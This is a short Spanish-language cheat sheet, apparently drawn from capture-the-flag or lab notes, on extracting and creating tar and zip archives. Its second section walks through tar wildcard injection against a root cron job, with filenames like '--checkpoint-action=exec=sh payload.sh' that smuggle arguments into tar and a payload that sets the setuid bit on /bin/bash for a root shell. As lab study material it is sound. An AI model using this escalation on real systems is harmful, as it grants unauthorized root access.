# Zip y tar — comprimir y extraer

Extracción y creación de ficheros comprimidos, y wildcard injection en `tar`.

## 6. Extraer ficheros comprimidos

```
tar -xvf archivo.tar        # .tar
tar -xzvf archivo.tar.gz    # .tar.gz (gzip)
unzip archivo.zip           # .zip
zip -r salida.zip carpeta/  # comprimir
```

- Letras: `x` extraer · `z` gzip · `v` verbose (va bien para ver qué saca) · `f` fichero.
- Ejemplos del repo: `unzip BurgerWithoutCheese.zip` (**GOIKO**), `unzip documents.zip` (**boda**), `tar -xvf backup.tar.gz` (**Operation Coldstart**, el backup que contenía `app.py`).

## 7. Wildcard injection en `tar` (cron como root)

Cuando un cron de root ejecuta `tar czf ... *` en un directorio escribible, los nombres de fichero se convierten en argumentos de `tar` (patrón de **Operation Coldstart**):

```
cd /DIRECTORIO_DEL_CRON
echo 'chmod +s /bin/bash' > payload.sh
chmod +x payload.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh payload.sh'
```

Esperar a que el cron corra (~1 minuto) y comprobar:

```
/bin/bash -p
id          # uid=webdev ... euid=0(root)
```

- `--checkpoint=1` + `--checkpoint-action=exec=sh ...` → `tar` ejecuta el script **como root** al expandir el comodín `*`.
- `touch --` con el `--` **separado** del nombre: si no, se fusionan y sale `touch: unrecognized option '---checkpoint=1'`.
- Rutas **absolutas** en el payload: el cron hace `cd` al directorio antes de lanzar `tar`.
- El usuario real sigue siendo el nuestro, pero el **euid es 0**; por eso se lanza `bash -p` (preserva el privilegio).
